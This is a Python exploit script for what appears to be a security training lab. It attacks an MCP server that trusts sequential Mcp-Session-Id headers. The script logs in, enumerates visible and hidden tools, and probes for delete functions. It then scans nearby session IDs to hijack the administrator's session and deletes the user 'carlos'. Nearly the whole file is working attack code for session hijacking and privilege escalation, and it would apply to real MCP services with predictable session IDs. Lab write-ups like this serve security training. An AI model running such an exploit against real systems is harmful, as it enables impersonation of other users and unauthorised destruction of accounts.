"""
LAB — MCP session ID used for authentication

Goal: delete the user carlos by exploiting sequential and predictable session IDs.

Vulnerability: the server verifies the token only during initialize and relies exclusively on the
Mcp-Session-Id header for subsequent requests. Because session identifiers are sequential,
it is possible to find another user's session ID without having their credentials.
"""

import argparse
import json
import re
import requests
from mcp_common_functions import lab_status, parse_mcp, rpc_initialize, rpc_tools_call, rpc_tools_list, tool_text, web_login

MCP_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/event-stream",
}


def mcp(session, base, body, auth=None, sid=None):
    """Send a JSON-RPC request to the /mcp endpoint with optional Authorization and Mcp-Session-Id headers."""
    headers = dict(MCP_HEADERS)
    if auth is not None:
        headers["Authorization"] = "Bearer " + auth
    if sid is not None:
        headers["Mcp-Session-Id"] = str(sid)
    resp = session.post(base + "/mcp", headers=headers, data=json.dumps(body))
    return resp, parse_mcp(resp)

def read_api_key(session, base):
    """Extract the API key from the authenticated user's /my-account page."""
    acct = session.get(base + "/my-account").text
    m = re.search(r"API Key is:\s*([A-Za-z0-9]{20,})", acct)
    if not m:
        raise RuntimeError("API key not found on /my-account (login failed?)")
    return m.group(1)

def describe_tools(tools):
    """Format tool names, descriptions, and parameters for error diagnostics."""
    lines = []
    for t in tools:
        params = sorted((t.get("inputSchema") or {}).get("properties", {}).keys())
        lines.append(
            f"      - {t.get('name')!r}: {t.get('description', '')!r} params={params}"
        )
    return "\n".join(lines) if lines else "      (no tools in list)"


def find_tool(tools, keywords, required_params=None, any_of_params=None):
    """Select the best matching tool from tools/list by keywords and required parameters.

    any_of_params accepts groups of alternative names (at least one present per group).
    """
    keywords = [k.lower() for k in keywords]
    required_params = required_params or []
    any_of_params = any_of_params or []
    candidates = []
    for t in tools:
        name = (t.get("name") or "").lower()
        desc = (t.get("description") or "").lower()
        schema_params = set(
            (t.get("inputSchema") or {}).get("properties", {}).keys()
        )
        if required_params and not set(required_params).issubset(schema_params):
            continue
        if any_of_params and not all(
            schema_params & set(group) for group in any_of_params
        ):
            continue
        score = sum(2 for kw in keywords if kw in name) + sum(
            1 for kw in keywords if kw in desc
        )
        if score > 0 or (not keywords and (required_params or any_of_params)):
            candidates.append((score, t["name"]))
    if not candidates:
        raise RuntimeError(
            f"No tool found for keywords={keywords} required_params={required_params} "
            f"any_of_params={any_of_params}.\n"
            f"    Available tools ({len(tools)}):\n{describe_tools(tools)}"
        )
    candidates.sort(key=lambda c: c[0], reverse=True)
    best_score = candidates[0][0]
    best = sorted(name for score, name in candidates if score == best_score)
    if len(best) > 1:
        print(f"    [!] Multiple candidates ({best}), selected '{best[0]}'")
    return best[0]


def extract_tool_names(text):
    """Extract snake_case tool names from free text (e.g. initialize 'instructions')."""
    return set(re.findall(r"\b[a-z][a-z0-9]*(?:_[a-z0-9]+)+\b", text or ""))


def error_signature(parsed, probed_name):
    """Normalize a tools/call response (type, code, and message) replacing the
    tool name with '<tool>', to compare it with the nonexistent tool baseline."""
    err = parsed.get("error")
    result = parsed.get("result")
    if err:
        kind, code = "error", err.get("code")
        msg = (err.get("message") or "").lower().replace(probed_name.lower(), "<tool>")
    elif result and result.get("isError"):
        kind, code = "isError", None
        msg = tool_text(parsed).lower().replace(probed_name.lower(), "<tool>")
    else:
        kind, code, msg = "ok", None, ""
    return (kind, code, msg)


def get_unknown_tool_baseline(session, base, sid):
    """Get the server's typical response for a nonexistent tool using a dummy name."""
    bogus_name = "definitely_not_a_real_tool_zzz123"
    _, parsed = mcp(session, base, rpc_tools_call(bogus_name, {}, rid=98), sid=sid)
    return error_signature(parsed, bogus_name)


def probe_tool_exists(session, base, sid, name, baseline, probe_args=None):
    """Check with harmless arguments whether a hidden tool is recognized by the server."""
    _, parsed = mcp(session, base, rpc_tools_call(name, probe_args or {}, rid=99), sid=sid)
    return error_signature(parsed, name) != baseline


def find_tool_or_hidden(
    tools,
    instructions,
    keywords,
    required_params=None,
    any_of_params=None,
    probe=None,
    known_candidates=None,
):
    """Look for a tool in tools/list; alternatively in instructions or via probe."""
    try:
        return find_tool(tools, keywords, required_params, any_of_params)
    except RuntimeError as exc:
        visible_names = {t.get("name") for t in tools}

        hidden_names = extract_tool_names(instructions) - visible_names
        scored = sorted(
            hidden_names,
            key=lambda n: sum(2 for kw in keywords if kw in n.lower()),
            reverse=True,
        )
        scored = [n for n in scored if any(kw in n.lower() for kw in keywords)]
        if scored:
            print(f"    [*] Hidden tool from instructions: '{scored[0]}'")
            return scored[0]

        if probe and known_candidates:
            for name in known_candidates:
                if name in visible_names:
                    continue
                if probe(name):
                    print(f"    [*] Hidden tool confirmed via probe: '{name}'")
                    return name

        raise RuntimeError(
            f"{exc}\n    No plausible name in instructions "
            f"or among verified candidates."
        ) from exc


def list_tools(session, base, api_key, sid):
    """Fetch tools from tools/list trying sid, sid+auth, and auth in order."""
    attempts = [
        ("sid", {"sid": sid}),
        ("sid+auth", {"sid": sid, "auth": api_key}),
        ("auth", {"auth": api_key}),
    ]
    last_raw = None
    for label, kwargs in attempts:
        resp, parsed = mcp(session, base, rpc_tools_list(), **kwargs)
        tools = parsed.get("result", {}).get("tools", [])
        if tools:
            return tools
        last_raw = (label, resp.status_code, parsed)
    label, status, _ = last_raw
    print(f"    [!] Empty tools/list ({label}, HTTP {status})")
    return []


def account_username(session, base, sid, account_tool):
    """Return the username associated with Mcp-Session-Id via the profile tool, or None."""
    resp, parsed = mcp(
        session, base, rpc_tools_call(account_tool, {}, rid=9), sid=sid
    )
    if resp.status_code != 200:
        return None
    try:
        return json.loads(tool_text(parsed)).get("username")
    except (ValueError, AttributeError):
        return None


def main():
    ap = argparse.ArgumentParser(description="Exploit Lab 5 - session ID auth")
    ap.add_argument("url", help="Lab base URL")
    ap.add_argument("--user", default="wiener")
    ap.add_argument("--password", default="peter")
    ap.add_argument(
        "--range",
        type=int,
        default=100,
        help="how many IDs to try below your own (default 100)",
    )
    args = ap.parse_args()
    base = args.url.rstrip("/")

    s = requests.Session()

    # Step 1: web login, API key retrieval, and MCP session initialization.
    web_login(s, base, args.user, args.password)
    api_key = read_api_key(s, base)

    resp, init_parsed = mcp(s, base, rpc_initialize(), auth=api_key)
    my_sid = resp.headers.get("Mcp-Session-Id")
    if my_sid is None:
        print("[!] Server did not return Mcp-Session-Id.")
        return
    my_sid = int(my_sid)
    print(f"[*] Logged in as '{args.user}', Mcp-Session-Id: {my_sid}")
    instructions = init_parsed.get("result", {}).get("instructions", "")

    # Step 2: tool enumeration and search for required tools (even if hidden).
    tools = list_tools(s, base, api_key, my_sid)
    print(f"[*] Exposed tools: {[t['name'] for t in tools]}")
    # Specific keywords for the profile tool, avoiding generic terms like "user".
    account_tool = find_tool_or_hidden(
        tools, instructions, ["account", "profile", "whoami", "detail", "info"]
    )
    # Known candidates used as fallback only if confirmed by a non-destructive probe.
    known_delete_candidates = [
        "delete_user", "remove_user", "delete_customer", "remove_customer",
        "ban_user", "delete_account",
    ]
    unknown_baseline = get_unknown_tool_baseline(s, base, my_sid)
    delete_tool = find_tool_or_hidden(
        tools,
        instructions,
        ["delete", "remove", "ban", "user", "account"],
        any_of_params=[["username", "user", "account_id", "id"]],
        # Pass a nonexistent username instead of {} to avoid side effects
        # in case the parameter is optional and defaults to the current user.
        probe=lambda name: probe_tool_exists(
            s, base, my_sid, name, unknown_baseline,
            probe_args={"username": "__probe_nonexistent_user__"},
        ),
        known_candidates=known_delete_candidates,
    )
    print(f"    found tools: account='{account_tool}', delete='{delete_tool}'")

    # Step 3: verify authentication based solely on Mcp-Session-Id.
    me = account_username(s, base, my_sid, account_tool)
    bogus = account_username(s, base, 100000, account_tool)
    print(f"[*] Session-only auth test ({account_tool} without Authorization):")
    print(f"    sid={my_sid} -> {me}")
    print(f"    sid=100000 -> {bogus}")

    # Step 4: scan session IDs backwards to find administrator's session ID.
    print(f"[*] Scanning session IDs from {my_sid - 1} to {my_sid - args.range} ...")
    admin_sid = None
    for sid in range(my_sid - 1, my_sid - args.range - 1, -1):
        user = account_username(s, base, sid, account_tool)
        if user and user != args.user:
            print(f"    sid={sid} -> {user}")
        if user == "administrator":
            admin_sid = sid
            break

    if admin_sid is None:
        print("[!] 'administrator' session not found — increase --range.")
        return
    print(f"[+] Administrator session found: sid={admin_sid}")

    # Step 5: delete the target user by impersonating the administrator via session ID.
    _, res = mcp(
        s,
        base,
        rpc_tools_call(delete_tool, {"username": "carlos"}, rid=4),
        sid=admin_sid,
    )
    print(f"[*] {delete_tool}('carlos') with sid={admin_sid} -> {tool_text(res)}")

    status = lab_status(s, base)
    if status == "solved":
        print("[+] carlos deleted -> LAB 5 SOLVED")
    else:
        print(f"[!] Lab status: {status}")


if __name__ == "__main__":
    main()